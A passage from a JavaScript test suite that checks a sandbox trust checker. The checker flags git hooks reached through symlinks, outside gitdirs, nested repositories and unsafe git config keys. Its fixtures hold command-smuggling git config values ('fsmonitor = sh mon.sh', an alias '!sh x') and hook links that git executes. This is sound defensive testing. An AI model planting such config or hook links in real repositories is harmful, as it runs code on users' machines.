  assert.equal(await asked('.vscode a link in the folder'), 'guarded-link');
  fs.rmSync(path.join(D, '.vscode'));
  fs.symlinkSync(OUT, path.join(D, 'src/.husky'));
  assert.equal(await asked('.husky a link on the way'), 'guarded-link');
  fs.rmSync(path.join(D, 'src/.husky'));
  // the request's time is bounded (looked at before each piece of work): past it, the rest is not plain — timeout
  let t = 0;
  const paths = [`${D}/src/a.js`, `${D}/src/b.js`, `${D}/src/c.js`];
  assert.deepEqual(coded.pathsPlain({ root: D, paths }, { now: () => 0 }).plain, [true, true, true], 'in time: all plain');
  const late = coded.pathsPlain({ root: D, paths }, { now: () => (t += 400) });
  const cut = late.plain.indexOf(false);
  assert.ok(cut > 0, 'the first in time, then the time ran out');
  assert.deepEqual(late.plain.slice(cut), paths.slice(cut).map(() => false));
  assert.deepEqual(late.each.slice(cut), paths.slice(cut).map(() => 'timeout'));
  // a .git file followed only to a real folder of the workspace: its folder guarded whole; its config read the same way
  const E = path.join(WS, 'edits-gitdir');
  const putE = (rel, text = 'x') => { fs.mkdirSync(path.dirname(path.join(E, rel)), { recursive: true }); fs.writeFileSync(path.join(E, rel), text); };
  putE('.git', 'gitdir: tools/repo\n');
  putE('tools/repo/HEAD', 'ref: refs/heads/main\n');
  putE('tools/repo/config', '[core]\n\tbare = false\n');
  putE('src/a.js'); putE('tools/build.js');
  const gitCases = [
    [`${E}/tools/repo/config`, false, 'the gitdir\'s config'], [`${E}/tools/repo/hooks/pre-commit`, false, 'its hooks'],
    [`${E}/tools/repo/info/attributes`, false, 'anything of its folder'], [`${E}/TOOLS/Repo/ınfo/x`, false, 'below the gitdir, another spelling'],
    [`${E}/src/a.js`, true, 'a plain file'], [`${E}/tools/build.js`, true, 'beside the gitdir'],
  ];
  const g = await call({ op: 'paths.plain', root: E, paths: gitCases.map((c) => c[0]) });
  assert.deepEqual(g.plain, gitCases.map((c) => c[1]), JSON.stringify(gitCases.map((c, i) => [c[2], g.plain?.[i]]).filter(([, got], i) => got !== gitCases[i][1])));
  putE('tools/repo/config', '[include]\n\tpath = ../../docs/git.inc\n');
  assert.deepEqual((await call({ op: 'paths.plain', root: E, paths: [`${E}/src/a.js`] })).plain, [false], 'its config read the same way');
  fs.writeFileSync(path.join(E, '.git'), `gitdir: ${OUT}\n`);
  assert.equal((await call({ op: 'paths.plain', root: E, paths: [`${E}/src/a.js`] })).why, 'gitdir-outside');
  fs.rmSync(E, { recursive: true });
  // a monorepo's package: the repository above it decides; a project in no repository at all: its own paths alone
  const M = path.join(WS, 'mono-edits'), P = path.join(M, 'pkg');
  fs.mkdirSync(path.join(M, '.git'), { recursive: true });
  fs.writeFileSync(path.join(M, '.git/HEAD'), 'ref: refs/heads/main\n');
  fs.writeFileSync(path.join(M, '.git/config'), '[core]\n\tfsmonitor = sh mon.sh\n');
  fs.mkdirSync(P);
  assert.deepEqual((await call({ op: 'paths.plain', root: P, paths: [`${P}/a.js`] })).plain, [false], 'the repository above');
  fs.writeFileSync(path.join(M, '.git/config'), '[core]\n\tbare = false\n');
  fs.symlinkSync(OUT, path.join(M, '.github'));
  assert.equal((await call({ op: 'paths.plain', root: P, paths: [`${P}/a.js`] })).why, 'guarded-link', 'a guarded link at the git root');
  fs.rmSync(path.join(M, '.github'));
  assert.deepEqual((await call({ op: 'paths.plain', root: P, paths: [`${P}/a.js`] })).plain, [true]);
  fs.rmSync(M, { recursive: true });
  const N = path.join(WS, 'no-repo');
  fs.mkdirSync(N);
  assert.deepEqual((await call({ op: 'paths.plain', root: N, paths: [`${N}/a.js`] })).plain, [true], 'no repository: its own paths alone');
  fs.rmSync(N, { recursive: true });
  // the Workspace itself (no trust step there): nothing is plain
  const w = await call({ op: 'paths.plain', paths: [`${D}/src/a.js`, `${D}/.git/HEAD`] });
  assert.deepEqual(w.plain, [false, false]);
  assert.equal(w.why, 'workspace');
  // a folder of this computer with no repository in it here: one around it on the computer would not be visible in
  // the sandbox, so nothing is plain (JON-449: asked, not recorded — a note from the Mac would not change the verdict)
  // (an earlier test made HOST a repository: with it, its own paths are plain; with its .git away, nothing is)
  assert.deepEqual((await call({ op: 'paths.plain', root: HOST, paths: [`${HOST}/a.js`] })).plain, [true], 'a repository in it');
  fs.renameSync(path.join(HOST, '.git'), path.join(HOST, '.git-away'));
  try {
    const h = await call({ op: 'paths.plain', root: HOST, paths: [`${HOST}/a.js`] });
    assert.deepEqual(h.plain, [false]);
    assert.equal(h.why, 'host-outer-repo');
  } finally { fs.renameSync(path.join(HOST, '.git-away'), path.join(HOST, '.git')); }
  // refusals: a root that is not a project folder, too many paths, no list
  assert.ok((await call({ op: 'paths.plain', root: `${D}/link`, paths: [] })).error);
  assert.ok((await call({ op: 'paths.plain', root: D, paths: Array.from({ length: 201 }, () => `${D}/a`) })).error);
  assert.ok((await call({ op: 'paths.plain', root: D })).error);
  fs.rmSync(D, { recursive: true });
  fs.rmSync(path.join(OUT, 'h'));
});


test('paths.plain: its 2 s bound holds — 200 paths under a folder of 50,000 entries answer in about 2 s at most, the rest not plain', () => {
  const B = path.join(WS, 'edits-crowded');
  fs.mkdirSync(path.join(B, 'sub'), { recursive: true });
  for (let i = 0; i < 50000; i++) fs.writeFileSync(path.join(B, 'sub', `f${i}`), '');
  try {
    const paths = Array.from({ length: 200 }, (_, i) => path.join(B, 'sub', `f${i}`));
    const t0 = Date.now();
    const r = coded.pathsPlain({ root: B, paths });
    const took = Date.now() - t0;
    assert.ok(took < 2600, `answered in ${took} ms`);
    assert.equal(r.plain.length, 200);
    // (each plain, or — past the time — not, said as timeout; never anything else)
    r.plain.forEach((x, i) => assert.ok(x === true || r.each?.[i] === 'timeout', `${i}: ${x} ${r.each?.[i]}`));
    // and when the time runs out on the way, what is left is not plain
    let t = 0;
    const slow = coded.pathsPlain({ root: B, paths }, { now: () => (t += 100) });
    const k = slow.plain.indexOf(false);
    assert.ok(k >= 0 && k < 200);
    assert.ok(slow.plain.slice(k).every((x) => x === false) && slow.each.slice(k).every((x) => x === 'timeout'));
  } finally { fs.rmSync(B, { recursive: true, force: true }); }
});
test('paths.plain: a link at or under any folder git runs hooks from leaves nothing plain (hook-link) — real git runs what it points to', async () => {
  const D = path.join(WS, 'hooklinks');
  const put = (rel, text = 'x', mode = 0o644) => { fs.mkdirSync(path.dirname(path.join(D, rel)), { recursive: true }); fs.writeFileSync(path.join(D, rel), text, { mode }); };
  fs.rmSync(D, { recursive: true, force: true });
  fs.mkdirSync(D, { recursive: true });
  git(D, 'init', '-q', '-b', 'main');
  // (a hook git runs: it leaves a mark — the control that git on your computer would run it)
  const MARK = path.join(D, 'ran');
  const script = (rel) => put(rel, `#!/bin/sh\necho ${rel} >> ${JSON.stringify(MARK)}\n`, 0o755);
  const commit = () => { fs.rmSync(MARK, { force: true }); try { execFileSync(GIT, ['-c', 'user.name=a', '-c', 'user.email=a@b.c', 'commit', '-q', '--allow-empty', '-m', 'x'], { cwd: D, env: PLAIN, stdio: 'ignore' }); } catch { /* a hook may fail */ } return fs.existsSync(MARK) ? fs.readFileSync(MARK, 'utf8').trim() : ''; };
  const ask = async (p = 'scripts/pre-commit.sh') => call({ op: 'paths.plain', root: D, paths: [`${D}/${p}`, `${D}/src/a.js`] });
  script('scripts/pre-commit.sh'); put('src/a.js');
  let r = await ask();
  assert.deepEqual([r.plain, r.why], [[true, true], undefined], 'no hook links: plain');
  // .git/hooks/pre-commit -> ../../scripts/pre-commit.sh (a common setup): git runs the script; nothing is plain
  fs.symlinkSync('../../scripts/pre-commit.sh', path.join(D, '.git/hooks/pre-commit'));
  assert.equal(commit(), 'scripts/pre-commit.sh', 'control: git runs the linked script');
  r = await ask();
  assert.deepEqual([r.plain, r.why, r.detail], [[false, false], 'hook-link', '.git/hooks/pre-commit']);
  fs.rmSync(path.join(D, '.git/hooks/pre-commit'));
  // .git/hooks -> ../githooks: git runs githooks/*; nothing is plain
  fs.renameSync(path.join(D, '.git/hooks'), path.join(D, 'hooks-was'));
  script('githooks/pre-commit');
  fs.symlinkSync('../githooks', path.join(D, '.git/hooks'));
  assert.equal(commit(), 'githooks/pre-commit', 'control: git runs hooks of the linked folder');
  r = await ask('githooks/pre-commit');
  assert.deepEqual([r.plain, r.why], [[false, false], 'hook-link']);
  fs.rmSync(path.join(D, '.git/hooks'));
  fs.renameSync(path.join(D, 'hooks-was'), path.join(D, '.git/hooks'));
  // a link deeper in a hooks folder: the same
  fs.mkdirSync(path.join(D, '.git/hooks/lib'));
  fs.symlinkSync('../../../scripts/pre-commit.sh', path.join(D, '.git/hooks/lib/common.sh'));
  assert.deepEqual((await ask()).why, 'hook-link', 'a link in a folder of hooks/');
  fs.rmSync(path.join(D, '.git/hooks/lib'), { recursive: true });
  // core.hooksPath (.husky): a link in it, or the folder itself a link
  git(D, 'config', 'core.hooksPath', '.husky');
  fs.mkdirSync(path.join(D, '.husky'));
  fs.symlinkSync('../scripts/pre-commit.sh', path.join(D, '.husky/pre-commit'));
  assert.equal(commit(), 'scripts/pre-commit.sh', 'control: git runs the hooksPath link');
  r = await ask();
  assert.deepEqual([r.plain, r.why], [[false, false], 'hook-link']);
  fs.rmSync(path.join(D, '.husky'), { recursive: true });
  fs.symlinkSync('githooks', path.join(D, '.husky'));
  assert.equal(commit(), 'githooks/pre-commit', 'control: a hooksPath that is a link');
  assert.deepEqual((await ask('githooks/pre-commit')).why, 'hook-link');
  fs.rmSync(path.join(D, '.husky'));
  fs.mkdirSync(path.join(D, '.husky'));
  script('.husky/pre-commit');
  r = await ask();
  assert.deepEqual([r.plain, r.why], [[true, true], undefined], 'a hooksPath of plain files: plain again (its own files guarded)');
  // folded spellings — a disk that folds names opens .husky as .HUSKY, hooks as Hooks: as git there would
  fs.rmSync(path.join(D, '.husky'), { recursive: true });
  fs.mkdirSync(path.join(D, '.HUSKY'));
  fs.symlinkSync('../scripts/pre-commit.sh', path.join(D, '.HUSKY/pre-commit'));
  const folds = fs.existsSync(path.join(D, '.husky'));   // (this disk folds names: git would run it — the control)
  if (folds) assert.equal(commit(), 'scripts/pre-commit.sh', 'control: git opens .husky as .HUSKY');
  assert.deepEqual((await ask()).why, 'hook-link', '.HUSKY for .husky');
  fs.rmSync(path.join(D, '.HUSKY'), { recursive: true });
  git(D, 'config', '--unset', 'core.hooksPath');
  fs.renameSync(path.join(D, '.git/hooks'), path.join(D, '.git/hooks-x'));
  fs.renameSync(path.join(D, '.git/hooks-x'), path.join(D, '.git/Hooks'));
  fs.symlinkSync('../../scripts/pre-commit.sh', path.join(D, '.git/Hooks/pre-commit'));
  if (folds) assert.equal(commit(), 'scripts/pre-commit.sh', 'control: git opens hooks as Hooks');
  assert.deepEqual((await ask()).why, 'hook-link', '.git/Hooks for .git/hooks');
  fs.rmSync(path.join(D, '.git/Hooks/pre-commit'));
  fs.renameSync(path.join(D, '.git/Hooks'), path.join(D, '.git/hooks-x'));
  fs.renameSync(path.join(D, '.git/hooks-x'), path.join(D, '.git/hooks'));
  // a submodule's hooks (modules/**/hooks)
  put('.git/modules/libs/sub/HEAD', 'ref: refs/heads/main\n'); put('.git/modules/libs/sub/config', '[core]\n\tbare = false\n');
  fs.mkdirSync(path.join(D, '.git/modules/libs/sub/hooks'));
  fs.symlinkSync('../../../../../scripts/pre-commit.sh', path.join(D, '.git/modules/libs/sub/hooks/pre-commit'));
  assert.deepEqual((await ask()).why, 'hook-link', 'a submodule\'s hook');
  // (a submodule named with a slash — modules/libs/sub —: its config read too)
  fs.rmSync(path.join(D, '.git/modules/libs/sub/hooks/pre-commit'));
  assert.deepEqual((await ask()).plain, [true, true], 'its hooks plain files');
  put('.git/modules/libs/sub/config', '[alias]\n\tx = !sh x\n');
  assert.deepEqual((await ask()).why, 'git-config-key', 'libs/sub\'s config');
  fs.rmSync(path.join(D, '.git/modules'), { recursive: true });
  // .githooks, .husky and .husky/_ looked at even when no config here names them (a core.hooksPath of the computer's
  // own git config may: the sandbox does not see it)
  for (const dir of ['.githooks', '.husky', '.husky/_']) {
    fs.mkdirSync(path.join(D, dir), { recursive: true });
    fs.symlinkSync(`${dir.split('/').map(() => '..').join('/')}/scripts/pre-commit.sh`, path.join(D, dir, 'pre-commit'));
    assert.deepEqual((await ask()).why, 'hook-link', `${dir}, named by no config here`);
    fs.rmSync(path.join(D, dir.split('/')[0]), { recursive: true });
  }
  // fail-closed: a hooks folder that cannot be listed, or past its cap
  fs.chmodSync(path.join(D, '.git/hooks'), 0o000);
  try {
    if (process.getuid?.() !== 0) assert.deepEqual((await ask()).why, 'git-unreadable', 'a hooks folder not listed');
  } finally { fs.chmodSync(path.join(D, '.git/hooks'), 0o755); }
  for (let i = 0; i <= coded.HOOK_ENTRIES_MAX; i++) fs.writeFileSync(path.join(D, `.git/hooks/h${i}.sample`), '');
  assert.deepEqual((await ask()).why, 'git-unreadable', 'more entries than it reads');
  for (let i = 0; i <= coded.HOOK_ENTRIES_MAX; i++) fs.rmSync(path.join(D, `.git/hooks/h${i}.sample`));
  assert.deepEqual((await ask()).plain, [true, true], 'as it was');
  // core.hooksPath in printable ASCII alone (a disk that folds names may open another folder by such a spelling)
  for (const v of ['.hu​sky', 'hooks ', '.huſky']) {
    fs.writeFileSync(path.join(D, '.git/config'), `[core]\n\tbare = false\n\thooksPath = ${v}\n`);
    const x = await ask();
    assert.deepEqual([x.why, x.detail], ['git-config-key', 'core.hookspath'], JSON.stringify(v));
  }
  fs.rmSync(D, { recursive: true, force: true });
  // (every code bn-coded gives has the code container's own words)
  const { PLAIN_SAID } = await import('../server/agents/session.mjs');
  assert.deepEqual(Object.keys(PLAIN_SAID).sort(), [...coded.PLAIN_WHY].sort());
});

test('gitConfigStrict: only what it reads plainly, the way git does', () => {
  assert.deepEqual(coded.gitConfigStrict('[core]\r\n\tbare = false\r\n[remote "o"]\n\turl = "https://x"\n\tprune\n'),
    [{ section: 'core', sub: null, key: 'bare', value: 'false' }, { section: 'remote', sub: 'o', key: 'url', value: 'https://x' }, { section: 'remote', sub: 'o', key: 'prune', value: null }]);
  for (const bad of ['[core] bare = x\n', '[core]\n\tx = a\\\nb\n', '[core]\n\tx = "a" "b"\n', '[core\n', '[a "b\\"c"]\n', 'x = 1\n', '[core]\n\t1x = a\n']) {
    assert.equal(coded.gitConfigStrict(bad), null, JSON.stringify(bad));
  }
  // UTF-8 text in a value (a name, a description in any script) is plain; anything else not ASCII is not: a key, a
  // section or subsection name, a comment — and in a value a control character (C0, C1), a line or paragraph
  // separator, a direction mark or override, a BOM, U+FFFD (bytes that were no UTF-8)
  assert.deepEqual(coded.gitConfigStrict('[user]\n\tname = José\n\temail = "josé@example.org"\n[branch "main"]\n\tdescription = 日本語の説明、漢字\n'),
    [{ section: 'user', sub: null, key: 'name', value: 'José' }, { section: 'user', sub: null, key: 'email', value: 'josé@example.org' },
      { section: 'branch', sub: 'main', key: 'description', value: '日本語の説明、漢字' }]);
  for (const bad of ['[user]\n\tname = a\u202eb\n', '[user]\n\tname = a\u2066b\u2069\n', '[user]\n\tname = a\u0085b\n', '[user]\n\tname = a\u009bb\n',
    '[user]\n\tname = a\u2028b\n', '[user]\n\tname = a\u200fb\n', '[user]\n\tname = a\u061cb\n', '[user]\n\tname = \ufeffa\n', '[user]\n\tname = a\ufffdb\n',
    '[user]\n\tname = a\u0007b\n', '[user]\n\tnamé = a\n', '[usér]\n\tname = a\n', '[remote "örigin"]\n\turl = x\n', '[user]\n# José\n\tname = a\n',
    '[user]\n\tname\u00a0= a\n', '[user]\n\tJosé\n', '\u00a0[user]\n']) {
    assert.equal(coded.gitConfigStrict(bad), null, JSON.stringify(bad));
  }
});

test('paths.plain: never inside another repository on the way — a .git below the project\'s, or a bare one\'s shape, nor one put together piece by piece (the request\'s own paths count)', async () => {
  const D = path.join(WS, 'nested');
  const put = (rel, text = 'x') => { fs.mkdirSync(path.dirname(path.join(D, rel)), { recursive: true }); fs.writeFileSync(path.join(D, rel), text); };
  put('.git/HEAD', 'ref: refs/heads/main\n'); put('.git/config', '[core]\n\tbare = false\n'); put('src/a.js');
  const ask = async (paths) => call({ op: 'paths.plain', root: D, paths: paths.map((p) => `${D}/${p}`) });
  // a vendored repository (its .git a file pointing anywhere, or a folder), a bare repository's shape
  put('vendor/lib/.git', 'gitdir: ../../tools/x\n'); put('vendor/lib/a.js');
  put('third/.GIT/HEAD', 'x'); put('bare/HEAD', 'ref: refs/heads/main\n'); fs.mkdirSync(path.join(D, 'bare/objects')); fs.mkdirSync(path.join(D, 'bare/refs'));
  let r = await ask(['src/a.js', 'vendor/lib/a.js', 'vendor/lib/new/b.js', 'third/x.js', 'bare/x.txt', 'vendorx/a.js']);
  assert.deepEqual(r.plain, [true, false, false, false, false, true]);
  assert.deepEqual(r.each, [null, 'nested-repo', 'nested-repo', 'nested-repo', 'nested-repo', null]);
  // put together piece by piece: every order of {config, HEAD, objects/x, refs/x}, in one request and across requests
  const pieces = ['config', 'HEAD', 'objects/x', 'refs/x'];
  const orders = (l) => (l.length <= 1 ? [l] : l.flatMap((x, i) => orders([...l.slice(0, i), ...l.slice(i + 1)]).map((o) => [x, ...o])));
  let n = 0;
  for (const order of orders(pieces)) {
    const F = `asm${n++}`;
    // one request: none of them plain together (HEAD or config beside objects/ or refs/ the request makes, and back)
    r = await ask(order.map((p) => `${F}/${p}`));
    assert.deepEqual(r.plain, order.map(() => false), `one request: ${order.join(', ')}`);
    // across requests: what is plain is written; never all three of a bare repository's shape
    for (const p of order) {
      if ((await ask([`${F}/${p}`])).plain[0]) put(`${F}/${p}`);
    }
    const there = (x) => fs.existsSync(path.join(D, F, x));
    assert.ok(!(there('HEAD') && there('objects') && there('refs')), `across requests: ${order.join(', ')} made ${['config', 'HEAD', 'objects', 'refs'].filter(there)}`);
    assert.ok(!(there('HEAD') && (there('objects') || there('refs'))), `across requests: ${order.join(', ')}: HEAD beside objects or refs`);
  }
  fs.rmSync(D, { recursive: true });
});

test('project.settings with an account: a plan session on claude:NAME is judged on the plugins that account has installed (its planHash and installed), the first account\'s record untouched', async () => {
  const { checkFiles, checkPlugins, hashOf } = await import('../server/trust.mjs');
  const D = path.join(WS, 'plugacct');
  fs.mkdirSync(path.join(D, '.claude'), { recursive: true });
  fs.writeFileSync(path.join(D, '.claude/settings.json'), JSON.stringify({ enabledPlugins: { 'fmt@acme': true } }));
  const rec = (dir, version) => {
    fs.mkdirSync(path.join(dir, 'plugins'), { recursive: true });
    fs.writeFileSync(path.join(dir, 'plugins', 'installed_plugins.json'), JSON.stringify({ version: 2, plugins: { 'fmt@acme': [{ scope: 'user', version }] } }));
  };
  const first = path.join(HOME, '.claude-subscription'), work = path.join(HOME, '.subscriptions', 'claude', 'work');
  rec(first, '0.9.0');
  fs.mkdirSync(work, { recursive: true });
  try {
    const r0 = await call({ op: 'project.settings', root: D });
    assert.deepEqual(r0.planPlugins[0], { id: 'fmt@acme', installed: true, versions: [{ version: '0.9.0', commit: null }] });
    // (the account has not installed it: the plugin is missing there, whatever the first account has)
    let r = await call({ op: 'project.settings', root: D, account: 'work' });
    assert.deepEqual(r.planPlugins.map((p) => [p.id, p.installed]), [['fmt@acme', false]]);
    assert.notEqual(r.planHash, r0.planHash);
    assert.equal(r.hash, r0.hash, 'Bedrock\'s hash does not depend on the account');
    // (installed there: its own version in the hash, and the code container recomputes the same hash)
    rec(work, '2.0.0');
    r = await call({ op: 'project.settings', root: D, account: 'work' });
    assert.deepEqual(r.planPlugins[0], { id: 'fmt@acme', installed: true, versions: [{ version: '2.0.0', commit: null }] });
    assert.equal(hashOf(checkFiles(r, D).files, checkPlugins(r).planPlugins), r.planHash);
    assert.notEqual(r.planHash, r0.planHash);
    // (an account that is not a folder there, or a path: refused, never read)
    for (const bad of ['nope', '../x', '/etc', 'A']) assert.match((await call({ op: 'project.settings', root: D, account: bad })).error ?? '', /no such account/, bad);
  } finally {
    fs.rmSync(first, { recursive: true, force: true });
    fs.rmSync(path.join(HOME, '.subscriptions'), { recursive: true, force: true });
  }
});

test('git.repos files: true (JON-1059) also lists the direct folders of the workspace that hold a common project file and are no repository; bounded, no link followed', async () => {
  const T0 = path.join(WS, 'scan');
  fs.mkdirSync(T0, { recursive: true });
  const mk = (rel, file) => { fs.mkdirSync(path.join(T0, rel), { recursive: true }); if (file) fs.writeFileSync(path.join(T0, rel, file), 'x'); };
  mk('js', 'package.json'); mk('py', 'pyproject.toml'); mk('goo', 'go.mod'); mk('html', 'index.html'); mk('gradle', 'build.gradle.kts'); mk('empty'); mk('readme', 'README.md');
  mk('repo', 'package.json'); fs.mkdirSync(path.join(T0, 'repo/.git'));                    // a repository with a package.json: listed as a repository only
  mk('node_modules', 'package.json'); mk('.hidden', 'package.json');                         // skipped names
  mk('linkedfile'); fs.symlinkSync(path.join(OUT, 'secret.txt'), path.join(T0, 'linkedfile/package.json'));   // a link is not a mark
  fs.symlinkSync(path.join(WS, 'p2'), path.join(T0, 'linkdir'));                             // a link to a folder is not a folder
  const root = coded.rootArg(T0);                                                          // (a root below the workspace: no scan)
  assert.equal(coded.gitRepos({ root, files: true }).folders, undefined);
  // the workspace itself: scan/ is not a mark folder, so look at a workspace-shaped root
  const top = { abs: T0, rel: '', top: T0 };
  const r = coded.gitRepos({ root: top, files: true });
  assert.deepEqual(r.folders.map((x) => x.path), ['goo', 'gradle', 'html', 'js', 'py']);
  assert.deepEqual(r.repos.map((x) => x.path), ['repo']);
  assert.equal(coded.gitRepos({ root: top }).folders, undefined, 'asked for with files: true only');
  // a cap on entries
  assert.equal(coded.gitRepos({ root: top, files: true, max: 2 }).folders.length, 2);
  // over the socket: the op passes the field on; the workspace has the folders of the earlier tests (p1 is a repository)
  const o = await call({ op: 'git.repos', files: true });
  assert.ok(Array.isArray(o.folders) && o.folders.every((x) => typeof x.path === 'string' && !x.path.includes('/')));
  assert.ok(!o.folders.some((x) => x.path === 'p1'), 'a repository is not listed twice');
  assert.equal((await call({ op: 'git.repos' })).folders, undefined);
  fs.rmSync(T0, { recursive: true, force: true });
});
